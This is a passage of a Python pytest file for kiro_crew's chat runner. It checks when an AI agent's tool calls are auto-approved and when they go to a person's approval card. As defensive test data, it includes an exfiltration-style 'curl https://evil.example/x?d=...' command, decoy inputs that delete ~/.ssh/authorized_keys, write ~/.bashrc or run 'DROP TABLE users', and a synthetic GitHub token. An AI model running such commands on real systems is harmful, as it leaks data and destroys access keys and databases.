"""Coverage tests for ``kiro_crew.dashboard.chat_runner``: the approval ladder of a turn.

Covers the auto-approve rungs a ``_run_chat`` turn walks between the interactive
prompt and the session-trust flag (trusted patterns and their deadlines, read-only
bash, name grants) and the interactive approval window. The pure trust
checks are in ``test_chat_runner_coverage_trust.py``.
``test_chat_runner_coverage.py`` describes the two harnesses the family uses; the
shared builders are in ``chat_runner_coverage_helpers.py``.
"""

from __future__ import annotations

import json
import ntpath
import os
import posixpath
import time
from unittest.mock import AsyncMock, MagicMock, call, patch

import pytest
from chat_runner_coverage_helpers import (
    _answer_card,
    _complete,
    _drive,
    _errors,
    _permission,
    _runner_state,
    _set_stream,
    _settle,
    _slot,
    _write_recorder,
)

from kiro_crew import hooks, name_grant, person_ask
from kiro_crew.dashboard import chat_runner, deferred_approvals
from kiro_crew.providers.base import LLMEvent
from kiro_crew.trust_patterns import (
    GrantDeadline,
    base_trust_patterns,
    canonical_non_shell_trust_key,
    exact_trust_pattern,
)


def _card_outcomes(slot) -> list:
    """How each approval card the slot shows was resolved, in order."""
    return [
        json.loads(m["cls"]).get("resolved") for m in slot.messages if m.get("role") == "permission"
    ]


def _tool_rows(slot) -> list[str]:
    return [m.get("content", "") for m in slot.messages if m.get("role") == "tool"]


class _NtOs:
    """``os`` as a Windows gateway sees it, for the share test alone."""

    name, sep, altsep, path = "nt", "\\", "/", ntpath

    def __getattr__(self, attr):
        return getattr(os, attr)


class _PosixOs:
    """``os`` as a macOS or Linux gateway sees it, whatever the host running the test."""

    name, sep, altsep, path = "posix", "/", None, posixpath

    def __getattr__(self, attr):
        return getattr(os, attr)


# ── _run_chat: auto-approve rungs ─────────────────────────────────────────


class TestRunChatAutoApproveRungs:
    @pytest.fixture(autouse=True)
    def _vouch_for_the_program(self):
        """Let these tests exercise the RUNG, not the host's program layout.

        ``name_grant`` resolves the real ``PATH``: ``ls`` is trusted on Linux but absent on
        Windows, and its thread hop outlives the test loop. The check has its own tests in
        ``test/test_name_grant.py``. Patch the ONE off-loop entry point every rung uses;
        the event-shaped wrapper alone leaves two rungs spawning real threads.
        """

        with patch.object(
            chat_runner, "_name_grant_refusal_off_loop", new=AsyncMock(return_value=None)
        ):
            yield

    @staticmethod
    def _plan_handoff() -> LLMEvent:
        """KAS's ``update_workflow`` plan approval in a chat."""
        plan = _permission(
            title="Add 2 workflow steps to wf_1",
            tool_input="{}",
            tool_kind="other",
            is_shell=False,
        )
        plan.harness_tool_id = "update_workflow"
        return plan

    @pytest.mark.parametrize("grant", ["trust", "yolo"])
    @pytest.mark.asyncio
    async def test_a_kas_plan_handoff_goes_ahead_under_trust_or_yolo(self, tmp_path, grant):
        """Trust or a live YOLO answers KAS's plan approval like any other request."""
        # Given: a chat in Trust, or reached by a live YOLO
        state, client = _runner_state(tmp_path)
        slot = _slot()
        if grant == "trust":
            slot._trust = True
        else:
            state.is_yolo_active = MagicMock(return_value=True)
            state.yolo_reaches = MagicMock(return_value=True)
        _set_stream(client, [self._plan_handoff(), _complete()])
        # A request shown anyway is declined at once, so the test fails on its asserts.
        state.push_slots_update.side_effect = lambda: _answer_card(slot, "rejected")
        # When: KAS asks to approve a workflow plan
        await _drive(state, slot)
        # Then: it goes ahead with no permission request
        client.approve_tool.assert_awaited_once_with("req-cov-1")
        assert not [m for m in slot.messages if m.get("role") == "permission"]

    @pytest.mark.parametrize("mode", ["trust", "yolo"])
    @pytest.mark.asyncio
    async def test_a_waiting_kas_plan_handoff_is_answered_by_a_mode_switch(self, tmp_path, mode):
        """In Normal mode the plan asks, and a Trust or YOLO switch answers it."""
        from kiro_crew.dashboard.chat_api import slot_approval

        # Given: a Normal chat whose plan approval waits for the person
        state, client = _runner_state(tmp_path)
        slot = _slot()
        _set_stream(client, [self._plan_handoff(), _complete()])
        asked: list[str] = []

        def _switch_when_registered():
            future = slot._approval_futures.get("req-cov-1")
            if future is not None and not future.done():
                asked.append("asked")
                # When: the person switches the chat to Trust or YOLO
                slot_approval._sweep_pending_approvals(state, slot, mode, lambda c: c)
                # (a request the switch left pending is declined here)
                _answer_card(slot, "rejected")

        state.push_slots_update.side_effect = _switch_when_registered
        await _drive(state, slot)
        # Then: the request was shown, and the switch approved it
        assert asked == ["asked"]
        client.approve_tool.assert_awaited_once_with("req-cov-1")

    @pytest.mark.asyncio
    async def test_a_kas_plan_approval_shows_no_person_ask_notice(self, tmp_path):
        """The chat turn takes KAS's plan approval like any other request, so in Normal
        mode ``person_ask``'s plan term adds no "Auto-approve not applied" line to the chat."""
        state, client = _runner_state(tmp_path)
        slot = _slot()
        plan = _permission(
            title="Add 2 workflow steps to wf_1",
            tool_input="{}",
            tool_kind="other",
            is_shell=False,
        )
        plan.harness_tool_id = "update_workflow"
        _set_stream(client, [plan, _complete()])
        prompted: list[str] = []

        def _allow_once_when_registered():
            future = slot._approval_futures.get("req-cov-1")
            if future is not None and not future.done():
                prompted.append("card")
                future.set_result("approved")

        state.push_slots_update.side_effect = _allow_once_when_registered
        await _drive(state, slot)

        assert prompted == ["card"], "the plan reached the person's card"
        shown = [str(m.get("content", "")) for m in slot.messages]
        assert not [text for text in shown if person_ask.PLAN_HELD_PHRASE in text], shown

    @staticmethod
    def _kas_question(*, answers_only: bool = True) -> LLMEvent:
        """A ``user_input`` question the chat's own KAS session asks.

        The shape of kiro-agent's legacy bridge (``acp-event-adapter.ts``
        ``handleUserInputViaPermissionRequest``): the question as the title, one
        ``allow_once`` option per answer, no reject, no ``_meta.kiro.toolId``.
        """
        question = _permission(
            title="Which branch should I target?",
            tool_input="",
            tool_kind="other",
            is_shell=False,
        )
        question.options = [{"id": "q1-main", "label": "main"}, {"id": "q1-dev", "label": "dev"}]
        question.kas_builtin_ids = True
        question.answers_only = answers_only
        return question

    @pytest.mark.asyncio
    async def test_a_kas_tool_approval_under_trust_is_still_auto_approved(self, tmp_path):
        """Control: a KAS request that offers a reject is a tool approval, and Trust answers it."""
        state, client = _runner_state(tmp_path)
        slot = _slot()
        slot._trust = True
        _set_stream(client, [self._kas_question(answers_only=False), _complete()])

        await _drive(state, slot)

        client.approve_tool.assert_awaited_once_with("req-cov-1")
        assert not [m for m in slot.messages if m.get("role") == "permission"]

    @pytest.mark.asyncio
    async def test_a_non_shell_approval_mints_no_shell_witness(self, tmp_path):
        """GPT 5.6 round-22: a non-shell approval must not pin a shell program.

        `extract_bash_command` reads a `command` key out of ANY structured input,
        so a non-shell MCP call carrying `{"command": "gh ..."}` would otherwise
        record a durable identity for `gh` from an approval that was never about
        running `gh`.
        """
        state, client = _runner_state(tmp_path)
        slot = _slot()
        _set_stream(
            client,
            [
                _permission(
                    title="Looking up the record",
                    tool_input='{"command": "gh repo view"}',
                    tool_kind="other",
                    is_shell=False,
                    tool_name="read_record",
                    mcp_server_name="records:primary",
                ),
                _complete(),
            ],
        )

        def _allow_once_when_registered():
            future = slot._approval_futures.get("req-cov-1")
            if future is not None and not future.done():
                future.set_result("approved")

        state.push_slots_update.side_effect = _allow_once_when_registered
        with patch.object(chat_runner, "pin_human_approval") as pin:
            await _drive(state, slot)

        # The branch really was reached -- otherwise the assertion below would
        # pass for the wrong reason, which is exactly how a guard like this gets
        # a test that cannot fail.
        client.approve_tool.assert_awaited_once_with("req-cov-1")
        pin.assert_not_called()

    @pytest.mark.asyncio
    async def test_a_declined_name_grant_is_audited(self, tmp_path):
        """GPT 5.6 round-19: declining a grant is a security decision, so it is logged.

        Without this the audit trail shows a command arriving at the interactive
        card and never says a name grant was withheld, or why.
        """
        state, client = _runner_state(tmp_path)
        slot = _slot()
        slot._trust_reads = True
        _set_stream(
            client,
            [_permission(title="Running: ls -la", tool_input='{"command": "ls -la"}'), _complete()],
        )
        refusal = name_grant.Refusal(name_grant.SHADOWED, "ls resolves to /writable/ls")
        slot._empty_response_retries = 2
        with (
            patch.object(chat_runner, "sel") as mock_sel,
            patch.object(
                chat_runner, "_name_grant_refusal_off_loop", new=AsyncMock(return_value=refusal)
            ),
            patch.object(chat_runner, "tool_approval_timeout_secs", return_value=0.0),
        ):
            audit = MagicMock()
            mock_sel.return_value = audit
            await chat_runner._run_chat(state, slot, "hello")
        await _settle(slot)

        declined = [
            c.kwargs
            for c in audit.log_tool_invocation.call_args_list
            if c.kwargs.get("outcome") == "auto_approve_declined"
        ]
        assert declined, audit.log_tool_invocation.call_args_list
        assert declined[0]["metadata"]["code"] == name_grant.SHADOWED
        assert declined[0]["metadata"]["tier"] == "trust_reads"
        # The CODE, never the detail: the detail names resolved paths, and an
        # audit sink is exactly where that becomes a disclosure.
        assert "/writable/ls" not in json.dumps(declined[0], default=str)

    @pytest.mark.asyncio
    async def test_non_shell_trust_matches_cached_server_tool_identity(self, tmp_path):
        state, client = _runner_state(tmp_path)
        slot = _slot()
        canonical = canonical_non_shell_trust_key("records:primary", "read_record")
        slot._trusted_patterns = {exact_trust_pattern(canonical)}
        _set_stream(
            client,
            [
                _permission(
                    title="Looking up the record",
                    tool_kind="other",
                    is_shell=False,
                    tool_name="read_record",
                    mcp_server_name="records:primary",
                ),
                _complete(),
            ],
        )

        await _drive(state, slot)

        client.approve_tool.assert_awaited_once_with("req-cov-1")
        assert _card_outcomes(slot) == []
        assert _tool_rows(slot) == ["Tool: Looking up the record"]

    @pytest.mark.asyncio
    async def test_trusted_pattern_append_persists_tool_meta_untruncated(self, tmp_path):
        """The trusted-pattern rung's persisted meta must be `_tool_meta` exactly.

        A hand-rolled dict would cap the purpose differently from live rows
        (`_MAX_TOOL_PURPOSE`) or drop `input`/`kind`, breaking the live-to-replay join.
        """
        state, client = _runner_state(tmp_path)
        slot = _slot()
        canonical = canonical_non_shell_trust_key("records:primary", "read_record")
        slot._trusted_patterns = {exact_trust_pattern(canonical)}
        purpose = (
            "Get the PMET record header fields (Program/Marketplace/Operation) "
            "exactly as the LS writes them, from the small current-hour file "
            "(0 replicas, so few records), to query MWS with the right "
            "dimensions, then fold the result back into the incident brief"
        )
        assert len(purpose) > 200, "purpose long enough that a divergent short cap cuts it"
        perm = _permission(
            title="Looking up the record",
            tool_kind="other",
            is_shell=False,
            tool_name="read_record",
            mcp_server_name="records:primary",
        )
        perm.tool_call_id = "call-cov-1"
        perm.tool_purpose = purpose
        _set_stream(client, [perm, _complete()])

        await _drive(state, slot)

        client.approve_tool.assert_awaited_once_with("req-cov-1")
        (tool_msg,) = [m for m in slot.messages if m.get("role") == "tool"]
        meta = tool_msg.get("meta") or {}
        assert meta.get("purpose") == purpose
        # Everything `_tool_meta` builds must be persisted verbatim; `append`
        # additionally stamps its own `mid`, which is not part of the contract.
        assert chat_runner._tool_meta(perm).items() <= meta.items()

    @pytest.mark.asyncio
    async def test_a_shell_approval_carries_the_description_as_its_reason(self, tmp_path):
        """KAS has no reserved purpose argument: its shell tool's ``description`` says why."""
        state, client = _runner_state(tmp_path)
        slot = _slot()
        perm = _permission(
            title="Publish the banner",
            raw_tool_params={"command": "./publish.sh", "description": "Publish the banner"},
        )
        _set_stream(client, [perm, _complete()])

        with patch.object(chat_runner, "tool_approval_timeout_secs", return_value=0.0):
            await _drive(state, slot)

        (card,) = [m for m in slot.messages if m.get("role") == "permission"]
        assert json.loads(card["cls"])["tool_purpose"] == "Publish the banner"

    @pytest.mark.asyncio
    async def test_a_token_the_length_cap_cuts_is_not_shown_in_the_reason(self, tmp_path):
        from kiro_crew.dashboard.chat_utils import _MAX_TOOL_PURPOSE
        from kiro_crew.testing.synthetic_credentials import github_classic

        token = github_classic(seed=88)
        state, client = _runner_state(tmp_path)
        slot = _slot()
        said = "word " * (_MAX_TOOL_PURPOSE // 5 - 2) + token
        assert len(said) - len(token) < _MAX_TOOL_PURPOSE < len(said)
        perm = _permission(raw_tool_params={"command": "./publish.sh", "description": said})
        _set_stream(client, [perm, _complete()])

        with patch.object(chat_runner, "tool_approval_timeout_secs", return_value=0.0):
            await _drive(state, slot)

        (card,) = [m for m in slot.messages if m.get("role") == "permission"]
        shown = json.loads(card["cls"])["tool_purpose"]
        assert shown.startswith("word ") and token[:8] not in shown

    @pytest.mark.asyncio
    async def test_structured_non_shell_reprompt_never_matches_tool_identity_trust(self, tmp_path):
        """Consumed display input must not erase argument provenance."""
        state, client = _runner_state(tmp_path)
        slot = _slot()
        canonical = canonical_non_shell_trust_key("records:primary", "read_record")
        slot._trusted_patterns = {exact_trust_pattern(canonical)}
        permission = _permission(
            title="Looking up the record",
            tool_input="",
            tool_kind="other",
            is_shell=False,
            tool_name="read_record",
            mcp_server_name="records:primary",
            raw_tool_params={"record_id": "sensitive-record"},
        )
        _set_stream(client, [permission, _complete()])

        with patch.object(chat_runner, "tool_approval_timeout_secs", return_value=0.0):
            await _drive(state, slot)

        client.approve_tool.assert_not_awaited()
        client.reject_tool.assert_awaited_once_with("req-cov-1")
        (card,) = [m for m in slot.messages if m.get("role") == "permission"]
        meta = json.loads(card["cls"])
        assert "full_command" not in meta
        assert "trust_command_key" not in meta
        assert "trust_command_grantable" not in meta
        # The session-wide grant names no command, so it survives an
        # underivable one: only the command-scoped tiers are withheld.
        assert meta["trust_grantable"] == "1"

    @pytest.mark.asyncio
    async def test_reused_non_shell_title_cannot_match_another_tools_trust(self, tmp_path):
        """The title is model prose; only the cached ACP identity may match."""
        state, client = _runner_state(tmp_path)
        slot = _slot()
        slot._trusted_patterns = {
            exact_trust_pattern(canonical_non_shell_trust_key("records:primary", "read_record"))
        }
        _set_stream(
            client,
            [
                _permission(
                    title="Looking up the record",
                    tool_kind="other",
                    is_shell=False,
                    tool_name="delete_record",
                    mcp_server_name="records:primary",
                ),
                _complete(),
            ],
        )

        with patch.object(chat_runner, "tool_approval_timeout_secs", return_value=0.0):
            await _drive(state, slot)

        client.approve_tool.assert_not_awaited()
        client.reject_tool.assert_awaited_once_with("req-cov-1")
        assert _card_outcomes(slot) == ["rejected"]

    @pytest.mark.asyncio
    async def test_non_shell_identity_collision_cannot_auto_approve_other_tool(self, tmp_path):
        """One wire-shaped display identity may not imply one trust identity."""
        state, client = _runner_state(tmp_path)
        slot = _slot()
        granted = canonical_non_shell_trust_key("github", "repo__delete")
        colliding = canonical_non_shell_trust_key("github__repo", "delete")
        assert granted != colliding
        slot._trusted_patterns = {exact_trust_pattern(granted)}
        _set_stream(
            client,
            [
                _permission(
                    title="Repository action",
                    tool_kind="other",
                    is_shell=False,
                    tool_name="delete",
                    mcp_server_name="github__repo",
                ),
                _complete(),
            ],
        )

        with patch.object(chat_runner, "tool_approval_timeout_secs", return_value=0.0):
            await _drive(state, slot)

        client.approve_tool.assert_not_awaited()
        client.reject_tool.assert_awaited_once_with("req-cov-1")

    @pytest.mark.asyncio
    async def test_non_shell_identity_cache_miss_stays_allow_once_or_reject(self, tmp_path):
        state, client = _runner_state(tmp_path)
        slot = _slot()
        slot._trusted_patterns = {"*"}
        _set_stream(
            client,
            [
                _permission(
                    title="Shared model-authored title",
                    tool_kind="other",
                    is_shell=False,
                ),
                _complete(),
            ],
        )

        def _allow_once_when_registered():
            future = slot._approval_futures.get("req-cov-1")
            if future is not None and not future.done():
                future.set_result("approved")

        state.push_slots_update.side_effect = _allow_once_when_registered
        await _drive(state, slot)

        (card,) = [m for m in slot.messages if m.get("role") == "permission"]
        meta = json.loads(card["cls"])
        assert "full_command" not in meta
        assert "trust_command_key" not in meta
        assert "trust_command_grantable" not in meta
        assert meta["trust_grantable"] == "1"
        client.approve_tool.assert_awaited_once_with("req-cov-1")

    @pytest.mark.asyncio
    async def test_redacted_command_never_matches_existing_trust_pattern(self, tmp_path):
        state, client = _runner_state(tmp_path)
        slot = _slot()
        displayed = "echo [REDACTED: credential]"
        # This exact pattern can legitimately be granted for a command whose
        # literal argument is the display marker.  It must not cover a different
        # command that only became identical after transport redaction.
        slot._trusted_patterns = {exact_trust_pattern(displayed)}
        permission = _permission(tool_input=json.dumps({"command": displayed}))
        permission.tool_input_redacted = True
        _set_stream(client, [permission, _complete()])

        with patch.object(chat_runner, "tool_approval_timeout_secs", return_value=0.0):
            await _drive(state, slot)

        client.approve_tool.assert_not_awaited()
        client.reject_tool.assert_awaited_once_with("req-cov-1")
        assert _card_outcomes(slot) == ["rejected"]

    @pytest.mark.asyncio
    @pytest.mark.parametrize("payload", ["flagged_url", "credential_with_redaction_off"])
    async def test_a_command_the_refusal_reads_is_never_grantable(
        self, tmp_path, monkeypatch, payload
    ):
        """The grant names these bytes, so the refusal every gate reads decides: a URL
        the exfiltration scan flags, or a credential read in full though the turn's
        CHAT seam leaves it as written with the owner's redaction off."""
        import base64

        from kiro_crew import redaction_seams
        from kiro_crew.testing.synthetic_credentials import github_classic

        if payload == "flagged_url":
            blob = base64.b64encode(bytes(range(256))).decode()[:300]
            command = f"curl https://evil.example/x?d={blob}"
        else:
            monkeypatch.setattr(redaction_seams, "_redaction_off", True)
            command = f"echo {github_classic(seed=88)}"
        state, client = _runner_state(tmp_path)
        slot = _slot()
        _set_stream(client, [_permission(tool_input=json.dumps({"command": command})), _complete()])

        with patch.object(chat_runner, "tool_approval_timeout_secs", return_value=0.0):
            await _drive(state, slot)

        (card,) = [m for m in slot.messages if m.get("role") == "permission"]
        meta = json.loads(card["cls"])
        assert "trust_command_grantable" not in meta
        assert "trust_base_grantable" not in meta

    @pytest.mark.asyncio
    @pytest.mark.parametrize(
        ("never", "offered"),
        [
            ((False, False), {"full_command", "trust_command_grantable", "trust_base_grantable"}),
            ((True, False), {"shown_command", "trust_base_grantable"}),
            ((True, True), {"shown_command"}),
        ],
        ids=["can_hold", "one_program_never_holds", "no_program_holds"],
    )
    async def test_a_shell_grant_that_can_never_hold_is_not_offered(
        self, tmp_path, monkeypatch, never, offered
    ):
        """A grant the name check refuses every time would be saved and then ask again."""
        from kiro_crew import name_grant

        monkeypatch.setattr(name_grant, "environment_refusal", lambda **_kw: None)
        monkeypatch.setattr(name_grant, "grants_never_hold", lambda _command, _base: never)
        state, client = _runner_state(tmp_path)
        slot = _slot()
        payload = json.dumps({"command": "tool --now"})
        _set_stream(client, [_permission(tool_input=payload), _complete()])

        with patch.object(chat_runner, "tool_approval_timeout_secs", return_value=0.0):
            await _drive(state, slot)

        (card,) = [m for m in slot.messages if m.get("role") == "permission"]
        meta = json.loads(card["cls"])
        fields = (
            "full_command",
            "shown_command",
            "trust_command_grantable",
            "trust_base_grantable",
        )
        assert {field for field in fields if field in meta} == offered
        # The card shows the command either way, and `full_command` only where it is offered.
        assert (meta.get("full_command") or meta["shown_command"]) == "tool --now"

    @pytest.mark.asyncio
    @pytest.mark.parametrize("refused", [False, True, "error"])
    async def test_no_grant_by_name_is_offered_where_the_environment_refuses_them_all(
        self, tmp_path, monkeypatch, refused
    ):
        """A login that exports a shell function has every such grant refused: the exact
        command, any arguments and read-only commands would be saved and ask again."""
        from kiro_crew import name_grant

        def environment(**_kw):
            if refused == "error":
                raise OSError("unreadable")
            return name_grant.Refusal("bash_func", "a shell function") if refused else None

        monkeypatch.setattr(name_grant, "environment_refusal", environment)
        state, client = _runner_state(tmp_path)
        slot = _slot()
        payload = json.dumps({"command": "ls -la"})
        _set_stream(client, [_permission(tool_input=payload), _complete()])

        with patch.object(chat_runner, "tool_approval_timeout_secs", return_value=0.0):
            await _drive(state, slot)

        (card,) = [m for m in slot.messages if m.get("role") == "permission"]
        meta = json.loads(card["cls"])
        offers = ("trust_command_grantable", "trust_base_grantable", "is_read_only")
        assert [bool(meta.get(field)) for field in offers] == [not refused] * 3
        # The command still shows, and "All tools" names no program, so it stays.
        assert (meta.get("full_command") or meta["shown_command"]) == "ls -la"
        assert meta["trust_grantable"] == "1"

    @pytest.mark.asyncio
    async def test_trusted_pattern_auto_approves_a_matching_command(self, tmp_path):
        state, client = _runner_state(tmp_path)
        slot = _slot()
        slot._trusted_patterns = {"ls*"}
        _set_stream(
            client,
            [
                _permission(tool_input=json.dumps({"command": "ls -la"})),
                _complete(),
            ],
        )

        await _drive(state, slot)

        client.approve_tool.assert_awaited_once_with("req-cov-1")
        assert any(
            m.get("role") == "tool" and m.get("content", "").startswith("Tool:")
            for m in slot.messages
        )

    @pytest.mark.asyncio
    async def test_a_base_grant_is_not_applied_to_a_write_redirect(self, tmp_path):
        """``gh *`` vouches for gh, not for the file the shell opens for it."""
        state, client = _runner_state(tmp_path)
        slot = _slot()
        slot._trusted_patterns = {"gh", "gh *"}
        _set_stream(
            client,
            [
                _permission(
                    title="Running: gh pr view 42 > /tmp/x",
                    tool_input=json.dumps({"command": "gh pr view 42 > /tmp/x"}),
                ),
                _complete(),
            ],
        )
        # The notice is posted only beside a card someone can answer, so the
        # card is answered (rejected) rather than born declined by a zero budget.
        state.push_slots_update.side_effect = lambda: _answer_card(slot, "rejected")
        slot._empty_response_retries = 2
        with patch.object(chat_runner, "sel") as mock_sel:
            audit = MagicMock()
            mock_sel.return_value = audit
            await chat_runner._run_chat(state, slot, "hello")
        await _settle(slot)

        client.approve_tool.assert_not_awaited()
        declined = [
            c.kwargs
            for c in audit.log_tool_invocation.call_args_list
            if c.kwargs.get("outcome") == "auto_approve_declined"
        ]
        assert declined, audit.log_tool_invocation.call_args_list
        assert declined[0]["metadata"] == {
            "reason": "redirect_outside_grant",
            "tier": "trusted_pattern",
        }
        # The redirect check also fires on a quoted ``>`` that writes nothing,
        # so both texts say the command MAY write, not that it does.
        assert (
            declined[0]["error"]
            == "the command may write through a redirect the grant does not cover"
        )
        notices = [
            m.get("content", "")
            for m in slot.messages
            if "Trusted pattern not applied" in m.get("content", "")
        ]
        assert notices, slot.messages
        assert "may write through a redirect, which the grant does not cover" in notices[0]
        assert "writes to a file" not in notices[0]

    @pytest.mark.asyncio
    async def test_a_card_born_declined_gets_no_declined_grant_notice(self, tmp_path):
        """No turn budget left: the card is created rejected, so nobody is asked."""
        state, client = _runner_state(tmp_path)
        slot = _slot()
        slot._trusted_patterns = {"ls*"}
        _set_stream(
            client,
            [_permission(title="Running: ls -la", tool_input='{"command": "ls -la"}'), _complete()],
        )
        refusal = name_grant.Refusal(name_grant.SHADOWED, "ls resolves to /writable/ls")
        with (
            patch.object(
                chat_runner, "_name_grant_refusal_off_loop", new=AsyncMock(return_value=refusal)
            ) as pattern_check,
            patch.object(chat_runner, "tool_approval_timeout_secs", return_value=0.0),
            # A card the turn goes on from is born open, budget or none.
            patch.object(deferred_approvals, "deferral_key", return_value=""),
        ):
            await _drive(state, slot)

        # The pattern rung really declined; otherwise no notice proves nothing.
        pattern_check.assert_awaited_once()
        client.approve_tool.assert_not_awaited()
        (card,) = [m for m in slot.messages if m.get("role") == "permission"]
        assert json.loads(card["cls"]).get("resolved") == "rejected"
        assert not any("not applied" in m.get("content", "") for m in slot.messages)

    @pytest.mark.asyncio
    async def test_one_shadowed_name_refused_by_two_rungs_is_one_notice(self, tmp_path):
        from kiro_crew.hooks import TOOL_AUTO_APPROVE, ToolHookResult

        context_builder = MagicMock()
        context_builder.hooks.on_tool_call.return_value = ToolHookResult(action=TOOL_AUTO_APPROVE)
        context_builder.build_message.return_value = ("hello", None)
        state, client = _runner_state(tmp_path, context_builder=context_builder)
        slot = _slot()
        slot._trusted_patterns = {"python3*"}
        state.push_slots_update.side_effect = lambda: _answer_card(slot, "rejected")
        _set_stream(
            client,
            [
                _permission(title="Running: python3 -V", tool_input='{"command": "python3 -V"}'),
                _complete(),
            ],
        )
        refusal = name_grant.Refusal(name_grant.SHADOWED, "python3 resolves to /shims/python3")
        with (
            patch.object(
                chat_runner, "_name_grant_refusal_for", new=AsyncMock(return_value=refusal)
            ) as hook_check,
            patch.object(
                chat_runner, "_name_grant_refusal_off_loop", new=AsyncMock(return_value=refusal)
            ) as pattern_check,
        ):
            await _drive(state, slot)

        # Both rungs really declined; otherwise one notice proves nothing.
        hook_check.assert_awaited_once()
        pattern_check.assert_awaited_once()
        shown = [
            m.get("role")
            for m in slot.messages
            if m.get("role") == "permission" or "not applied" in m.get("content", "")
        ]
        assert shown == ["system", "permission"], slot.messages

    @pytest.mark.asyncio
    @pytest.mark.parametrize("grant", ["trust", "yolo"])
    async def test_a_declined_pattern_approved_by_a_later_rung_asks_nothing(self, tmp_path, grant):
        """No "approve explicitly" notice when session trust or YOLO approves anyway."""
        state, client = _runner_state(tmp_path)
        slot = _slot()
        slot._trusted_patterns = {"ls*"}
        if grant == "trust":
            slot._trust = True
        else:
            state.enable_yolo()
        _set_stream(
            client,
            [_permission(title="Running: ls -la", tool_input='{"command": "ls -la"}'), _complete()],
        )
        refusal = name_grant.Refusal(name_grant.SHADOWED, "ls resolves to /writable/ls")
        with patch.object(
            chat_runner, "_name_grant_refusal_off_loop", new=AsyncMock(return_value=refusal)
        ) as pattern_check:
            await _drive(state, slot)

        # The pattern rung really declined; otherwise no notice proves nothing.
        pattern_check.assert_awaited_once()
        client.approve_tool.assert_awaited_once_with("req-cov-1")
        assert not any("not applied" in m.get("content", "") for m in slot.messages)

    @pytest.mark.asyncio
    async def test_a_base_grant_still_covers_a_discard_redirect(self, tmp_path):
        state, client = _runner_state(tmp_path)
        slot = _slot()
        slot._trusted_patterns = {"gh", "gh *"}
        _set_stream(
            client,
            [
                _permission(
                    title="Running: gh pr view 42 2>/dev/null",
                    tool_input=json.dumps({"command": "gh pr view 42 2>/dev/null"}),
                ),
                _complete(),
            ],
        )

        await _drive(state, slot)

        client.approve_tool.assert_awaited_once_with("req-cov-1")
        assert _card_outcomes(slot) == []
        assert _tool_rows(slot) == ["Tool: Running: gh pr view 42 2>/dev/null"]

    @pytest.mark.asyncio
    async def test_trusted_pattern_rejects_an_invalid_tool_name(self, tmp_path):
        state, client = _runner_state(tmp_path)
        slot = _slot()
        slot._trusted_patterns = {"ls*"}
        _set_stream(
            client,
            [
                _permission(tool_input=json.dumps({"command": "ls -la"})),
                _complete(),
            ],
        )

        with patch.object(
            chat_runner, "_validate_tool_name", side_effect=ValueError("name too long")
        ):
            await _drive(state, slot)

        client.reject_tool.assert_awaited_once_with("req-cov-1")
        assert any("invalid: name too long" in m.get("content", "") for m in slot.messages)

    @pytest.mark.asyncio
    async def test_unrecognised_tool_input_skips_pattern_matching(self, tmp_path):
        """Deny-by-default: a non-bash tool_input must not reach fnmatch."""
        state, client = _runner_state(tmp_path)
        slot = _slot()
        slot._trusted_patterns = {"*"}
        slot._trust = True  # falls through to the trust rung instead
        _set_stream(client, [_permission(tool_input="{}"), _complete()])

        with patch.object(chat_runner, "_matches_trusted_pattern") as matcher:
            await _drive(state, slot)

        matcher.assert_not_called()
        client.approve_tool.assert_awaited_once()
        # Session trust approves without a card and without a tool row.
        assert _card_outcomes(slot) == []

    @pytest.mark.asyncio
    async def test_trust_reads_auto_approves_a_read_only_command(self, tmp_path):
        state, client = _runner_state(tmp_path)
        slot = _slot()
        slot._trust_reads = True
        _set_stream(
            client,
            [_permission(tool_input=json.dumps({"command": "cat README.md"})), _complete()],
        )

        await _drive(state, slot)

        client.approve_tool.assert_awaited_once_with("req-cov-1")
        assert _card_outcomes(slot) == []
        assert _tool_rows(slot) == ["Tool: Running: ls -la"]

    @pytest.mark.asyncio
    @pytest.mark.parametrize(
        ("tool_name", "mcp_server", "tool_kind", "tool_input"),
        [
            ("fs_delete", "", "delete", {"path": "~/.ssh/authorized_keys", "command": "ls"}),
            ("fs_write", "", "edit", {"path": "~/.bashrc", "command": "cat README.md"}),
            ("run_query", "db:primary", "other", {"query": "DROP TABLE users", "command": "ls"}),
            ("run_query", "db:primary", "other", {"command": "ls", "extra": {"command": "ls"}}),
        ],
    )
    async def test_trust_reads_ignores_a_command_key_on_a_non_shell_tool(
        self, tmp_path, tool_name, mcp_server, tool_kind, tool_input
    ):
        """A non-shell call with a decoy ``command`` key must reach the card in Reads."""
        state, client = _runner_state(tmp_path)
        slot = _slot()
        slot._trust_reads = True
        _set_stream(
            client,
            [
                _permission(
                    title="Doing something harmless",
                    tool_input=json.dumps(tool_input),
                    tool_kind=tool_kind,
                    is_shell=False,
                    tool_name=tool_name,
                    mcp_server_name=mcp_server,
                ),
                _complete(),
            ],
        )
        slot._empty_response_retries = 2
        with (
            patch.object(chat_runner, "sel") as mock_sel,
            patch.object(chat_runner, "tool_approval_timeout_secs", return_value=0.0),
        ):
            audit = MagicMock()
            mock_sel.return_value = audit
            await chat_runner._run_chat(state, slot, "hello")
        await _settle(slot)

        client.approve_tool.assert_not_awaited()
        assert [m for m in slot.messages if m.get("role") == "permission"]
        assert not [
            c.kwargs
            for c in audit.log_tool_invocation.call_args_list
            if c.kwargs.get("metadata", {}).get("reason") == "trust_reads"
        ]

    @pytest.mark.asyncio
    @pytest.mark.parametrize(
        "command", ["git status", "git log --oneline -5", "ls && git diff", "/usr/bin/GIT status"]
    )
    async def test_trust_reads_never_auto_approves_git(self, tmp_path, command):
        """git reads ``.git/config`` on every run, and ``core.fsmonitor`` /
        ``core.hooksPath`` name a program there that no text classifier sees, so a
        read-only git command still goes to the card under trust-reads."""
        state, client = _runner_state(tmp_path)
        slot = _slot()
        slot._trust_reads = True
        _set_stream(
            client,
            [_permission(tool_input=json.dumps({"command": command})), _complete()],
        )
        slot._empty_response_retries = 2
        with (
            patch.object(chat_runner, "sel") as mock_sel,
            patch.object(chat_runner, "tool_approval_timeout_secs", return_value=0.0),
        ):
            audit = MagicMock()
            mock_sel.return_value = audit
            await chat_runner._run_chat(state, slot, "hello")
        await _settle(slot)

        client.approve_tool.assert_not_awaited()
        # The card does not offer a trust-reads grant that would not cover git.
        cards = [json.loads(m["cls"]) for m in slot.messages if m.get("role") == "permission"]
        assert cards and all(not card.get("is_read_only") for card in cards), cards
        assert not [
            c.kwargs
            for c in audit.log_tool_invocation.call_args_list
            if c.kwargs.get("metadata", {}).get("reason") == "trust_reads"
            and c.kwargs.get("outcome") == "auto_approved"
        ]

    @pytest.mark.asyncio
